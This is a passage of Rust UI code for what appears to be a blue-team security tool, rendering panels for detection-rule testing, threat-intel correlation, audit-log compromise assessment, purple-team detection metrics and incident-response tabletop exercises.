    let t = cx.theme();
    let ink = grid::Ink::of(t);
    let st = &app.blue_crypto;

    let engine_select = ui::select("blue-crypto-det-engine", "Rule engine")
        .options(DETECTION_ENGINE_LABELS)
        .selected(Some(detection_kind_index(st.det_kind)))
        .open(st.det_kind_open)
        .on_open(|s, open| s.blue_crypto.det_kind_open = open)
        .on_choose(|s, idx| switch_detection_engine_action(s, detection_kind_from_index(idx)));
    let bar = ui::toolbar("blue-crypto-det-bar", st.splits.input_w(width))
        .start(select_item(
            cx,
            engine_select.max_w(160.0).build(cx),
            &DETECTION_ENGINE_LABELS,
            160.0,
        ))
        .end(run_item(cx, "blue-crypto-det-run", "Run tests", |s| {
            run_detection_suite_action(s, true);
        }))
        .more(
            MenuOption::new("Load sample rule and cases").on_press(|s: &mut App, _| {
                let kind = s.blue_crypto.det_kind;
                switch_detection_engine_action(s, kind);
            }),
        )
        .build(app, cx);

    let rule_lang = match st.det_kind {
        DetectionRuleKind::Sigma | DetectionRuleKind::Falco => "yaml",
        DetectionRuleKind::Yara => "text",
    };
    let input = region(
        "blue-crypto-det-left",
        t,
        bar,
        [
            editor_region(
                cx,
                "blue-crypto-det-rule-code",
                "Rule",
                CodeEditor::new(
                    "blue-crypto-det-rule",
                    "Detection rule source",
                    st.det_rule_input.as_str(),
                )
                .language(rule_lang)
                .on_change(|s: &mut App, _, v| s.blue_crypto.det_rule_input = v),
            ),
            editor_region(
                cx,
                "blue-crypto-det-fixtures-code",
                "Test cases",
                CodeEditor::new(
                    "blue-crypto-det-fixtures",
                    "Detection test cases JSON",
                    st.det_fixtures_input.as_str(),
                )
                .language("json")
                .on_change(|s: &mut App, _, v| s.blue_crypto.det_fixtures_input = v),
            ),
        ],
    );

    let rw = st.splits.result_w(width);
    let verdict: Vec<El<App>> = st
        .det_report
        .as_ref()
        .map(|rep| {
            ui::tag(
                cx,
                if rep.passed { "Passed" } else { "Failed" },
                if rep.passed {
                    Tone::Success
                } else {
                    Tone::Danger
                },
            )
        })
        .into_iter()
        .collect();
    let mut scroll = result_scroll(cx, "blue-crypto-det-report-scroll");
    if let Some(err) = &st.det_error {
        scroll = scroll.child(ui::tool::failed(
            cx,
            "blue-crypto-det-error",
            err,
            |s: &mut App, _| run_detection_suite_action(s, true),
        ));
    }
    if let Some(rep) = &st.det_report {
        let quiet_unless = |n: usize, tone: Tone| if n == 0 { Tone::Neutral } else { tone };
        scroll = scroll.child(summary(
            cx,
            "blue-crypto-det-metrics",
            [
                ("Rule", rep.rule_name.clone(), Tone::Neutral),
                ("True positives", rep.tp.to_string(), Tone::Neutral),
                (
                    "False positives",
                    rep.fp.to_string(),
                    quiet_unless(rep.fp, Tone::Warning),
                ),
                ("True negatives", rep.tn.to_string(), Tone::Neutral),
                (
                    "False negatives",
                    rep.fn_count.to_string(),
                    quiet_unless(rep.fn_count, Tone::Warning),
                ),
                (
                    "Precision",
                    format!("{:.0}%", rep.precision * 100.0),
                    Tone::Neutral,
                ),
                (
                    "Recall",
                    format!("{:.0}%", rep.recall * 100.0),
                    Tone::Neutral,
                ),
            ],
        ));
        let lines = rep
            .case_results
            .iter()
            .enumerate()
            .map(|(idx, cr)| {
                let tone = |tone| tone_ink(cx.theme(), tone);
                grid::Line::new(
                    format!("blue-crypto-det-case-{idx}"),
                    vec![
                        grid::mono(&ink, cr.case_id.as_str(), ink.body),
                        grid::words(
                            &ink,
                            if cr.expected_match { "Match" } else { "Benign" },
                            ink.body,
                        ),
                        grid::words(
                            &ink,
                            if cr.actual_match { "Matched" } else { "Silent" },
                            ink.body,
                        ),
                        grid::words(
                            &ink,
                            if cr.correct { "Correct" } else { "Mismatch" },
                            tone(if cr.correct {
                                Tone::Success
                            } else {
                                Tone::Danger
                            }),
                        ),
                        grid::mono(&ink, cr.matched_indicators.join(", "), ink.body),
                    ],
                )
            })
            .collect();
        scroll = scroll.child(
            grid::Table::new(
                &grid::Ink::of(cx.theme()),
                &[
                    grid::Col::fill("Case", 160.0),
                    grid::Col::text("Expected", 88.0),
                    grid::Col::text("Actual", 88.0),
                    grid::Col::text("Result", 88.0),
                    grid::Col::text("Indicators", 160.0).drops(1),
                ],
            )
            .fit(rw)
            .block("blue-crypto-det-cases", lines),
        );
    } else if st.det_error.is_none() {
        scroll = scroll.child(note(
            cx,
            "blue-crypto-det-empty",
            "Run the tests to check the rule against its cases.",
            Some(
                ui::button(cx, "blue-crypto-det-empty-run", "Run tests", Kind::Quiet)
                    .on_press(|s: &mut App, _| run_detection_suite_action(s, true))
                    .build(cx),
            ),
        ));
    }

    if let Some(pack) = &st.det_pack {
        let export_text = match st.det_export_format {
            ExportFormat::SigmaYaml => pack.sigma_yaml.clone(),
            ExportFormat::Kql => pack.kql_query.clone(),
            ExportFormat::Spl => pack.spl_query.clone(),
        };
        let copy = export_text.clone();
        let format_select = ui::select("blue-crypto-det-export-fmt", "Export format")
            .options(EXPORT_FORMAT_LABELS)
            .selected(Some(st.det_export_format.index()))
            .open(st.det_export_open)
            .on_open(|s, open| s.blue_crypto.det_export_open = open)
            .on_choose(|s, idx| s.blue_crypto.det_export_format = ExportFormat::from_index(idx))
            .max_w(150.0)
            .build(cx);
        scroll = scroll
            .child(ui::section_header(
                cx,
                "blue-crypto-det-pack-head",
                "Export",
                [
                    format_select,
                    ui::icon_button(
                        cx,
                        "blue-crypto-det-copy-export",
                        "Copy query",
                        Builtin::Copy,
                    )
                    .on_press(move |s: &mut App, act: &mut Act| {
                        act.copy(copy.clone());
                        s.toast(Tone::Success, "Copied exported detection query.");
                    })
                    .build(cx),
                    ui::icon_button(
                        cx,
                        "blue-crypto-det-export",
                        "Export the rule pack again",
                        Builtin::Download,
                    )
                    .on_press(|s: &mut App, _| export_detection_pack_action(s))
                    .build(cx),
                ],
            ))
            .child(preview(cx, "blue-crypto-det-pack", &export_text));
    }

    let result = col()
        .key("blue-crypto-det-right")
        .w_full()
        .h_full()
        .child(ui::section_header(
            cx,
            "blue-crypto-det-report-head",
            "Test results",
            verdict,
        ))
        .child(scroll);

    tool(app, cx, "blue-crypto-det-body", width, input, result)
}

// ---- Tab 3: CTI & Forensics ---------------------------------------------------------------

fn view_cti_forensics_tab(app: &App, cx: &Cx, width: f32) -> El<App> {
    let t = cx.theme();
    let st = &app.blue_crypto;
    let view_select = ui::select("blue-crypto-cti-view", "Source")
        .options(CTI_VIEW_LABELS)
        .selected(Some(st.cti_view.index()))
        .open(st.cti_view_open)
        .on_open(|s, open| s.blue_crypto.cti_view_open = open)
        .on_choose(|s, idx| s.blue_crypto.cti_view = CtiView::from_index(idx));
    let mut bar = ui::toolbar("blue-crypto-cti-bar", st.splits.input_w(width)).start(select_item(
        cx,
        view_select.max_w(160.0).build(cx),
        &CTI_VIEW_LABELS,
        160.0,
    ));
    let rw = st.splits.result_w(width);

    let (input_body, result) = match st.cti_view {
        CtiView::ThreatIntel => {
            bar = bar.end(run_item(
                cx,
                "blue-crypto-cti-correlate",
                "Correlate",
                |s| {
                    correlate_cti_action(s, true);
                },
            ));
            let body = vec![
                option_row(
                    cx,
                    "blue-crypto-cti-options",
                    "Target",
                    row().child(
                        ui::chip_toggle(
                            cx,
                            "blue-crypto-cti-sample-toggle",
                            "Include sample target",
                            st.cti_include_sample_target,
                        )
                        .on_change(|s: &mut App, _, on| {
                            s.blue_crypto.cti_include_sample_target = on;
                            correlate_cti_action(s, true);
                        })
                        .build(cx),
                    ),
                ),
                editor_region(
                    cx,
                    "blue-crypto-kev-input-code",
                    "CISA KEV catalog",
                    CodeEditor::new(
                        "blue-crypto-kev-input",
                        "CISA KEV JSON",
                        st.kev_input.as_str(),
                    )
                    .language("json")
                    .on_change(|s: &mut App, _, v| s.blue_crypto.kev_input = v),
                ),
                editor_region(
                    cx,
                    "blue-crypto-stix-input-code",
                    "STIX 2.1 bundle",
                    CodeEditor::new(
                        "blue-crypto-stix-input",
                        "STIX 2.1 bundle JSON",
                        st.stix_input.as_str(),
                    )
                    .language("json")
                    .on_change(|s: &mut App, _, v| s.blue_crypto.stix_input = v),
                ),
            ];
            (body, cti_report(app, cx, rw))
        }
        CtiView::AuditLog => {
            let src_select = ui::select("blue-crypto-audit-src", "Audit log source")
                .options(AUDIT_SOURCE_LABELS)
                .selected(Some(audit_source_index(st.audit_source)))
                .open(st.audit_source_open)
                .on_open(|s, open| s.blue_crypto.audit_source_open = open)
                .on_choose(|s, idx| {
                    s.blue_crypto.audit_sel = 0;
                    switch_audit_source_action(s, audit_source_from_index(idx));
                });
            bar = bar
                .start(select_item(
                    cx,
                    src_select.max_w(180.0).build(cx),
                    &AUDIT_SOURCE_LABELS,
                    180.0,
                ))
                .end(run_item(cx, "blue-crypto-audit-run", "Assess", |s| {
                    run_audit_assessment_action(s, true);
                }));
            let body = vec![ui::code_editor(
                cx,
                "blue-crypto-audit-input-code",
                CodeEditor::new(
                    "blue-crypto-audit-input",
                    "Audit log JSON or JSONL",
                    st.audit_input.as_str(),
                )
                .language("json")
                .on_change(|s: &mut App, _, v| s.blue_crypto.audit_input = v),
            )];
            (body, audit_report(app, cx, rw))
        }
        CtiView::PurpleTeam => {
            bar = bar.end(run_item(cx, "blue-crypto-purple-run", "Compute", |s| {
                run_purple_mttd_action(s, true);
            }));
            let body = vec![ui::code_editor(
                cx,
                "blue-crypto-purple-input-code",
                CodeEditor::new(
                    "blue-crypto-purple-input",
                    "Purple-team simulation events JSON",
                    st.purple_input.as_str(),
                )
                .language("json")
                .on_change(|s: &mut App, _, v| s.blue_crypto.purple_input = v),
            )];
            (body, purple_report(app, cx, rw))
        }
    };
    let input = region("blue-crypto-cti-left", t, bar.build(app, cx), input_body);
    tool(app, cx, "blue-crypto-cti-body", width, input, result)
}

/// The threat-intel result: the feeds' figures, then the workspace findings and assets they
/// match.
fn cti_report(app: &App, cx: &Cx, width: f32) -> El<App> {
    let ink = grid::Ink::of(cx.theme());
    let st = &app.blue_crypto;
    let mut scroll = result_scroll(cx, "blue-crypto-cti-report-scroll");
    if let Some(err) = &st.cti_error {
        scroll = scroll.child(ui::tool::failed(
            cx,
            "blue-crypto-cti-error",
            err,
            |s: &mut App, _| correlate_cti_action(s, true),
        ));
    }
    match &st.cti_report {
        Some(corr) => {
            let hits = |n: usize, tone: Tone| if n > 0 { tone } else { Tone::Neutral };
            let stix = st.stix_summary.as_ref();
            scroll = scroll.child(summary(
                cx,
                "blue-crypto-cti-metrics",
                [
                    (
                        "KEV entries",
                        st.kev_entries.len().to_string(),
                        Tone::Neutral,
                    ),
                    (
                        "KEV hits",
                        corr.kev_hit_count.to_string(),
                        hits(corr.kev_hit_count, Tone::Danger),
                    ),
                    (
                        "STIX indicators",
                        stix.map_or(0, |s| s.iocs.len()).to_string(),
                        Tone::Neutral,
                    ),
                    (
                        "Threat actors",
                        stix.map_or(0, |s| s.threat_actors.len()).to_string(),
                        Tone::Neutral,
                    ),
                    (
                        "Indicator hits",
                        corr.stix_ioc_hit_count.to_string(),
                        hits(corr.stix_ioc_hit_count, Tone::Warning),
                    ),
                    (
                        "Workspace assets",
                        st.workspace_asset_count.to_string(),
                        Tone::Neutral,
                    ),
                    (
                        "Stored findings",
                        st.workspace_finding_count.to_string(),
                        Tone::Neutral,
                    ),
                ],
            ));
            if corr.matched_findings.is_empty() && corr.matched_assets.is_empty() {
                scroll = scroll.child(note(
                    cx,
                    "blue-crypto-cti-empty",
                    "No workspace asset or finding matches the KEV entries or STIX indicators.",
                    (!st.cti_include_sample_target).then(|| {
                        ui::button(
                            cx,
                            "blue-crypto-cti-empty-sample",
                            "Include sample target",
                            Kind::Quiet,
                        )
                        .on_press(|s: &mut App, _| {
                            s.blue_crypto.cti_include_sample_target = true;
                            correlate_cti_action(s, true);
                        })
                        .build(cx)
                    }),
                ));
            } else {
                let findings = corr.matched_findings.iter().enumerate().map(|(idx, mf)| {
                    grid::Line::new(
                        format!("blue-crypto-cti-finding-{idx}"),
                        vec![
                            grid::words(&ink, "Finding", ink.body),
                            grid::mono(&ink, mf.finding_id.as_str(), ink.body),
                            grid::words(&ink, mf.title.as_str(), ink.body),
                            grid::words(
                                &ink,
                                if mf.ransomware_linked {
                                    "KEV, ransomware"
                                } else if mf.in_kev {
                                    "CISA KEV"
                                } else {
                                    "STIX indicator"
                                },
                                tone_ink(cx.theme(), Tone::Warning),
                            ),
                            grid::figure(&ink, format!("+{}", mf.priority_boost)),
                            grid::figure(&ink, mf.recommended_priority_score.to_string()),
                        ],
                    )
                });
                let assets = corr.matched_assets.iter().enumerate().map(|(idx, ma)| {
                    grid::Line::new(
                        format!("blue-crypto-cti-asset-{idx}"),
                        vec![
                            grid::words(&ink, "Asset", ink.body),
                            grid::mono(&ink, ma.asset_id.as_str(), ink.body),
                            grid::words(&ink, ma.asset_label.as_str(), ink.body),
                            grid::words(&ink, "", ink.body),
                            grid::figure(&ink, format!("+{}", ma.priority_boost)),
                            grid::figure(&ink, ""),
                        ],
                    )
                });
                scroll = scroll.child(
                    grid::Table::new(
                        &grid::Ink::of(cx.theme()),
                        &[
                            grid::Col::text("Kind", 72.0),
                            grid::Col::text("ID", 120.0).drops(2),
                            grid::Col::fill("Name", 160.0),
                            grid::Col::text("Source", 120.0).drops(1),
                            grid::Col::num("Boost", 64.0),
                            grid::Col::num("Score", 64.0).drops(3),
                        ],
                    )
                    .fit(width)
                    .block("blue-crypto-cti-matches", findings.chain(assets).collect()),
                );
            }
        }
        None if st.cti_error.is_none() => {
            scroll = scroll.child(note(
                cx,
                "blue-crypto-cti-idle",
                "Correlate the feeds with the workspace's assets and findings.",
                None,
            ));
        }
        None => {}
    }
    col()
        .key("blue-crypto-cti-right")
        .w_full()
        .h_full()
        .child(ui::section_header(
            cx,
            "blue-crypto-cti-report-head",
            "Matches",
            std::iter::empty::<El<App>>(),
        ))
        .child(scroll)
}

/// The audit-log result: the assessment's figures, its findings and the chosen one's account.
fn audit_report(app: &App, cx: &Cx, width: f32) -> El<App> {
    let ink = grid::Ink::of(cx.theme());
    let st = &app.blue_crypto;
    let mut scroll = result_scroll(cx, "blue-crypto-audit-scroll");
    let mut trailing = Vec::new();
    if let Some(err) = &st.audit_error {
        scroll = scroll.child(ui::tool::failed(
            cx,
            "blue-crypto-audit-err",
            err,
            |s: &mut App, _| run_audit_assessment_action(s, true),
        ));
    }
    match &st.audit_report {
        Some(ca) => {
            let risk_tone = if ca.risk_score >= 70 {
                Tone::Danger
            } else if ca.risk_score > 0 {
                Tone::Warning
            } else {
                Tone::Success
            };
            trailing.push(ui::tag(
                cx,
                format!("Risk {} of 100", ca.risk_score),
                risk_tone,
            ));
            let tl = st.audit_timeline.as_ref();
            scroll = scroll
                .child(summary(
                    cx,
                    "blue-crypto-audit-summary",
                    [
                        (
                            "Source",
                            AUDIT_SOURCE_LABELS
                                .get(audit_source_index(st.audit_source))
                                .map_or_else(|| ca.source.to_string(), |l| (*l).to_string()),
                            Tone::Neutral,
                        ),
                        ("Findings", ca.findings.len().to_string(), Tone::Neutral),
                        (
                            "Actors",
                            tl.map_or(0, |t| t.unique_actors).to_string(),
                            Tone::Neutral,
                        ),
                        (
                            "Source IPs",
                            tl.map_or(0, |t| t.unique_source_ips).to_string(),
                            Tone::Neutral,
                        ),
                        (
                            "Techniques",
                            ca.attack_techniques_observed.join(", "),
                            Tone::Neutral,
                        ),
                    ],
                ))
                .child(note(cx, "blue-crypto-audit-techniques", &ca.summary, None));
            if ca.findings.is_empty() {
                scroll = scroll.child(note(
                    cx,
                    "blue-crypto-audit-clean",
                    "No sign of compromise in this log.",
                    None,
                ));
            } else {
                let sel = st.audit_sel.min(ca.findings.len() - 1);
                let lines = ca
                    .findings
                    .iter()
                    .enumerate()
                    .map(|(idx, cf)| {
                        grid::Line::new(
                            format!("blue-crypto-audit-finding-{idx}"),
                            vec![
                                grid::words(
                                    &ink,
                                    forensic_severity_label(cf.severity),
                                    tone_ink(cx.theme(), forensic_severity_tone(cf.severity)),
                                ),
                                grid::mono(&ink, cf.id.as_str(), ink.body),
                                grid::mono(&ink, cf.actor.as_str(), ink.body),
                                grid::words(&ink, cf.title.as_str(), ink.body),
                                grid::mono(&ink, cf.attack_techniques.join(", "), ink.body),
                            ],
                        )
                        .chosen(idx == sel, move |s: &mut App| s.blue_crypto.audit_sel = idx)
                    })
                    .collect();
                scroll = scroll.child(
                    grid::Table::new(
                        &grid::Ink::of(cx.theme()),
                        &[
                            grid::Col::text("Severity", 96.0),
                            grid::Col::text("ID", 120.0).drops(2),
                            grid::Col::text("Actor", 140.0).drops(1),
                            grid::Col::fill("Finding", 160.0),
                            grid::Col::text("Techniques", 120.0).drops(3),
                        ],
                    )
                    .fit(width)
                    .block("blue-crypto-audit-findings", lines),
                );
                if let Some(cf) = ca.findings.get(sel) {
                    scroll = scroll.child(detail(
                        cx,
                        "blue-crypto-audit-detail",
                        &cf.title,
                        &[
                            ("", &cf.summary),
                            ("Containment", &cf.recommended_containment),
                        ],
                    ));
                }
            }
        }
        None if st.audit_error.is_none() => {
            scroll = scroll.child(note(
                cx,
                "blue-crypto-audit-idle",
                "Assess the log to look for signs of compromise.",
                None,
            ));
        }
        None => {}
    }
    col()
        .key("blue-crypto-audit-right")
        .w_full()
        .h_full()
        .child(ui::section_header(
            cx,
            "blue-crypto-audit-head",
            "Compromise assessment",
            trailing,
        ))
        .child(scroll)
}

/// The purple-team result: detection figures, then each technique's rate and times.
fn purple_report(app: &App, cx: &Cx, width: f32) -> El<App> {
    let ink = grid::Ink::of(cx.theme());
    let st = &app.blue_crypto;
    let mut scroll = result_scroll(cx, "blue-crypto-purple-scroll");
    if let Some(err) = &st.purple_error {
        scroll = scroll.child(ui::tool::failed(
            cx,
            "blue-crypto-purple-err",
            err,
            |s: &mut App, _| run_purple_mttd_action(s, true),
        ));
    }
    let secs = |v: Option<f64>| v.map_or_else(|| "None".to_string(), |v| format!("{v:.0} s"));
    match &st.purple_report {
        Some(mttd) => {
            scroll = scroll.child(summary(
                cx,
                "blue-crypto-purple-metrics",
                [
                    (
                        "Detected",
                        format!(
                            "{} of {}",
                            mttd.detected_simulations, mttd.total_simulations
                        ),
                        if mttd.missed_simulations == 0 {
                            Tone::Success
                        } else {
                            Tone::Warning
                        },
                    ),
                    (
                        "Rate",
                        format!("{:.0}%", mttd.detection_rate * 100.0),
                        Tone::Neutral,
                    ),
                    (
                        "Median time to detect",
                        secs(mttd.median_mttd_secs),
                        Tone::Neutral,
                    ),
                    ("p95", secs(mttd.p95_mttd_secs), Tone::Neutral),
                    (
                        "Blind spots",
                        if mttd.blind_spots.is_empty() {
                            "None".to_string()
                        } else {
                            mttd.blind_spots.join(", ")
                        },
                        if mttd.blind_spots.is_empty() {
                            Tone::Success
                        } else {
                            Tone::Danger
                        },
                    ),
                ],
            ));
            let lines = mttd
                .per_technique
                .iter()
                .enumerate()
                .map(|(idx, tech)| {
                    let status = if tech.is_blind_spot {
                        ("Blind spot", Tone::Danger)
                    } else {
                        ("Detected", Tone::Success)
                    };
                    grid::Line::new(
                        format!("blue-crypto-purple-tech-{idx}"),
                        vec![
                            grid::mono(&ink, tech.attack_technique_id.as_str(), ink.body),
                            grid::words(&ink, tech.technique_name.as_str(), ink.body),
                            grid::figure(&ink, format!("{:.0}%", tech.detection_rate * 100.0)),
                            grid::figure(&ink, secs(tech.median_mttd_secs)),
                            grid::figure(&ink, secs(tech.p95_mttd_secs)),
                            grid::words(&ink, status.0, tone_ink(cx.theme(), status.1)),
                        ],
                    )
                })
                .collect();
            scroll = scroll.child(
                grid::Table::new(
                    &grid::Ink::of(cx.theme()),
                    &[
                        grid::Col::text("Technique", 96.0),
                        grid::Col::fill("Name", 160.0),
                        grid::Col::num("Detected", 80.0),
                        grid::Col::num("Median", 72.0).drops(2),
                        grid::Col::num("p95", 72.0).drops(3),
                        grid::Col::text("Status", 96.0).drops(1),
                    ],
                )
                .fit(width)
                .block("blue-crypto-purple-techs", lines),
            );
        }
        None if st.purple_error.is_none() => {
            scroll = scroll.child(note(
                cx,
                "blue-crypto-purple-idle",
                "Compute detection times from the simulation events.",
                None,
            ));
        }
        None => {}
    }
    col()
        .key("blue-crypto-purple-right")
        .w_full()
        .h_full()
        .child(ui::section_header(
            cx,
            "blue-crypto-purple-head",
            "Detection coverage",
            std::iter::empty::<El<App>>(),
        ))
        .child(scroll)
}

// ---- Tab 4: IR Tabletop Simulator (NIST SP 800-61r3) --------------------------------------

fn tabletop_scenario_short_label(scenario: &TabletopScenario) -> String {
    match scenario.id.as_str() {
        "ransomware-ad-compromise" => "Ransomware and AD takeover".to_string(),
        "oauth-supply-chain-token-leak" => "OAuth supply-chain leak".to_string(),
        "cloud-iam-escalation" => "Cloud IAM privilege pivot".to_string(),
        "genai-prompt-injection-exfil" => "GenAI prompt exfiltration".to_string(),
        _ => truncate_chars(&scenario.title, 28),
    }
}

fn view_tabletop_tab(app: &App, cx: &Cx, width: f32) -> El<App> {
    let t = cx.theme();
    let tk = Tokens::of(t);
    let st = &app.blue_crypto;

    let titles: Vec<String> = st
        .tabletop_scenarios
        .iter()
        .map(tabletop_scenario_short_label)
        .collect();
    let title_refs: Vec<&str> = titles.iter().map(String::as_str).collect();
    let scenario_select = ui::select("blue-crypto-tt-scenario", "Scenario")
        .options(titles.iter().cloned())
        .selected(Some(st.tabletop_scenario_idx))
        .open(st.tabletop_scenario_open)
        .on_open(|s, open| s.blue_crypto.tabletop_scenario_open = open)
        .on_choose(|s, idx| start_tabletop_scenario_action(s, idx, true));
    let complete = st
        .tabletop_session
        .as_ref()
        .is_some_and(TabletopSession::is_complete);
    let scenario_idx = st.tabletop_scenario_idx;
    let mut bar = ui::toolbar("blue-crypto-tt-bar", st.splits.input_w(width))
        .start(select_item(
            cx,
            scenario_select.max_w(220.0).build(cx),
            &title_refs,
            220.0,
        ))
        .end(
            Item::new(
                ui::button(cx, "blue-crypto-tt-restart", "Restart", Kind::Quiet)
                    .on_press(move |s: &mut App, _| {
                        start_tabletop_scenario_action(s, scenario_idx, true);
                    })
                    .build(cx),
                ui::control_w(t, "Restart", false),
            )
            .fold(
                1,
                MenuOption::new("Restart").on_press(move |s: &mut App, _| {
                    start_tabletop_scenario_action(s, scenario_idx, true);
                }),
            ),
        );
    bar = if complete {
        bar.end(Item::new(
            ui::button(cx, "blue-crypto-tt-finalize", "Finalize", Kind::Primary)
                .icon(Builtin::Check)
                .on_press(|s: &mut App, _| finalize_tabletop_action(s))
                .build(cx),
            ui::control_w(t, "Finalize", true),
        ))
    } else {
        bar.end(run_item(
            cx,
            "blue-crypto-tt-submit",
            "Submit",
            advance_tabletop_action,
        ))
    };

    let mut body = col().w_full().grow(1.0).h(0.0).fade_scroll_y(
        cx,
        "blue-crypto-tt-left-scroll",
        ui::Surface::Island,
    );
    if let Some(err) = &st.tabletop_error {
        body = body.child(ui::tool::failed(
            cx,
            "blue-crypto-tt-error",
            err,
            |s: &mut App, _| advance_tabletop_action(s),
        ));
    }
    match &st.tabletop_session {
        Some(session) => {
            let scenario = session.scenario();
            let total = scenario.injects.len();
            let done = session.evaluations().len().min(total);
            body = body
                .child(detail(
                    cx,
                    "blue-crypto-tt-scenario-detail",
                    &scenario.title,
                    &[("", &scenario.summary)],
                ))
                .child(summary(
                    cx,
                    "blue-crypto-tt-scenario-facts",
                    [
                        (
                            "Difficulty",
                            sentence_case(scenario.difficulty.as_str()),
                            Tone::Neutral,
                        ),
                        ("Inject", format!("{done} of {total}"), Tone::Neutral),
                        (
                            "Techniques",
                            scenario.attack_techniques.join(", "),
                            Tone::Neutral,
                        ),
                    ],
                ));
            match session.current_inject() {
                Some(inject) => {
                    body = body
                        .child(
                            col()
                                .key("blue-crypto-tt-inject")
                                .w_full()
                                .shrink(0.0)
                                .child(detail(
                                    cx,
                                    "blue-crypto-tt-inject-detail",
                                    &format!("{}. {}", inject.sequence, inject.title),
                                    &[("", &inject.narrative)],
                                ))
                                .child(summary(
                                    cx,
                                    "blue-crypto-tt-inject-facts",
                                    [
                                        ("Phase", inject.phase.as_str().to_string(), Tone::Neutral),
                                        (
                                            "At",
                                            format!("T+{} min", inject.timestamp_offset_mins),
                                            Tone::Neutral,
                                        ),
                                        (
                                            "Worth",
                                            format!("{} points", inject.max_points()),
                                            Tone::Neutral,
                                        ),
                                    ],
                                ))
                                .children((!inject.artifacts.is_empty()).then(|| {
                                    preview(
                                        cx,
                                        "blue-crypto-tt-artifacts",
                                        &inject.artifacts.join("\n"),
                                    )
                                })),
                        )
                        .child(ui::section_header(
                            cx,
                            "blue-crypto-tt-choices-head",
                            "Response",
                            std::iter::empty::<El<App>>(),
                        ));
                    let mut choices = col().key("blue-crypto-tt-choices").w_full().shrink(0.0);
                    for (idx, choice) in inject.choices.iter().enumerate() {
                        let selected =
                            st.tabletop_selected_choice.as_deref() == Some(choice.id.as_str());
                        let id = choice.id.clone();
                        let mut line = col()
                            .key(format!("blue-crypto-tt-choice-{idx}"))
                            .role(Role::Radio)
                            .label(choice.label.clone())
                            .checked(selected)
                            .w_full()
                            .pad_xy(tk.inset, tk.gap)
                            .gap(space::XXS)
                            .align(Align::Start)
                            .cursor(Cursor::Pointer)
                            .hover_fill(if selected {
                                ui::color::selection(t)
                            } else {
                                ui::color::hover(t)
                            })
                            .on_press(move |s: &mut App| {
                                s.blue_crypto.tabletop_selected_choice = Some(id.clone());
                            })
                            .child(
                                ui::text::body_strong(t, choice.label.as_str())
                                    .min_w(0.0)
                                    .tooltip(choice.label.clone()),
                            )
                            .child(
                                ui::text::body(t, choice.description.as_str())
                                    .color(t.colors.text_muted),
                            );
                        if selected {
                            line = line.fill(ui::color::selection(t));
                        }
                        choices = choices.child(line);
                    }
                    body = body.child(choices).child(
                        col().w_full().shrink(0.0).pad_xy(tk.inset, tk.block).child(
                            ui::text_area(
                                "blue-crypto-tt-rationale",
                                "Rationale",
                                st.tabletop_rationale_input.clone(),
                            )
                            .placeholder(
                                "Rationale: controls, containment, evidence and communications…",
                            )
                            .min_height(96.0)
                            .on_change(|s: &mut App, _, v| {
                                s.blue_crypto.tabletop_rationale_input = v;
                            })
                            .build(cx),
                        ),
                    );
                }
                None => {
                    body = body.child(note(
                        cx,
                        "blue-crypto-tt-complete-banner",
                        "Every inject is answered. Finalize to write the after-action report.",
                        None,
                    ));
                }
            }
        }
        None => {
            body = body.child(note(
                cx,
                "blue-crypto-tt-idle",
                "Choose a scenario to start the exercise.",
                None,
            ));
        }
    }
    let input = region("blue-crypto-tt-left", t, bar.build(app, cx), [body]);

    tool(
        app,
        cx,
        "blue-crypto-tt-body",
        width,
        input,
        tabletop_report(app, cx, st.splits.result_w(width)),
    )
}

/// The exercise's score: the figures, each phase's points, the missed controls, the decisions
/// so far and, once finalized, the after-action report.
fn tabletop_report(app: &App, cx: &Cx, width: f32) -> El<App> {
    let ink = grid::Ink::of(cx.theme());
    let st = &app.blue_crypto;
    let mut scroll = result_scroll(cx, "blue-crypto-tt-right-scroll");
    if let Some(session) = &st.tabletop_session {
        let earned: u32 = session.evaluations().iter().map(|e| e.earned_points).sum();
        let max_so_far: u32 = session.evaluations().iter().map(|e| e.max_points).sum();
        let pct: u8 = if max_so_far == 0 {
            0
        } else {
            let v = (u64::from(earned) * 100 + u64::from(max_so_far) / 2) / u64::from(max_so_far);
            u8::try_from(v.min(100)).unwrap_or(100)
        };
        let phases = st.tabletop_aar.as_ref().map_or_else(
            || live_phase_breakdown(session),
            |a| a.phase_breakdown.clone(),
        );
        let missed = st.tabletop_aar.as_ref().map_or_else(
            || live_missed_controls(session),
            |a| a.missed_controls.clone(),
        );
        scroll = scroll.child(summary(
            cx,
            "blue-crypto-tt-metrics",
            [
                (
                    "Score",
                    format!("{pct}%"),
                    if max_so_far == 0 {
                        Tone::Neutral
                    } else if pct >= 75 {
                        Tone::Success
                    } else {
                        Tone::Warning
                    },
                ),
                ("Points", format!("{earned} of {max_so_far}"), Tone::Neutral),
                (
                    "Injects",
                    format!(
                        "{} of {}",
                        session.evaluations().len(),
                        session.scenario().injects.len()
                    ),
                    Tone::Neutral,
                ),
                (
                    "Missed controls",
                    missed.len().to_string(),
                    if missed.is_empty() {
                        Tone::Success
                    } else {
                        Tone::Warning
                    },
                ),
            ],
        ));
        let lines = phases
            .iter()
            .enumerate()
            .map(|(idx, p)| {
                let tone = if p.inject_count == 0 {
                    Tone::Neutral
                } else if p.score_percent >= 75 {
                    Tone::Success
                } else {
                    Tone::Warning
                };
                grid::Line::new(
                    format!("blue-crypto-tt-phase-{idx}"),
                    vec![
                        grid::words(&ink, p.phase.to_string(), ink.body),
                        grid::figure(&ink, p.inject_count.to_string()),
                        grid::figure(&ink, format!("{} of {}", p.earned_points, p.max_points)),
                        grid::data(
                            &grid::Ink::of(cx.theme()),
                            format!("{}%", p.score_percent),
                            tone_ink(cx.theme(), tone),
                        )
                        .text_align(TextAlign::End),
                    ],
                )
            })
            .collect();
        scroll = scroll
            .child(ui::section_header(
                cx,
                "blue-crypto-tt-phases-head",
                "Phases",
                std::iter::empty::<El<App>>(),
            ))
            .child(
                grid::Table::new(
                    &grid::Ink::of(cx.theme()),
                    &[
                        grid::Col::fill("Phase", 160.0),
                        grid::Col::num("Injects", 72.0),
                        grid::Col::num("Points", 96.0),
                        grid::Col::num("Score", 72.0),
                    ],
                )
                .fit(width)
                .block("blue-crypto-tt-phases", lines),
            )
            .child(ui::section_header(
                cx,
                "blue-crypto-tt-missed-head",
                "Missed controls",
                std::iter::empty::<El<App>>(),
            ));
        scroll = if missed.is_empty() {
            scroll.child(note(
                cx,
                "blue-crypto-tt-missed",
                "No control missed so far.",
                None,
            ))
        } else {
            scroll.child(
                grid::Table::new(
                    &grid::Ink::of(cx.theme()),
                    &[grid::Col::fill("Control", 160.0)],
                )
                .fit(width)
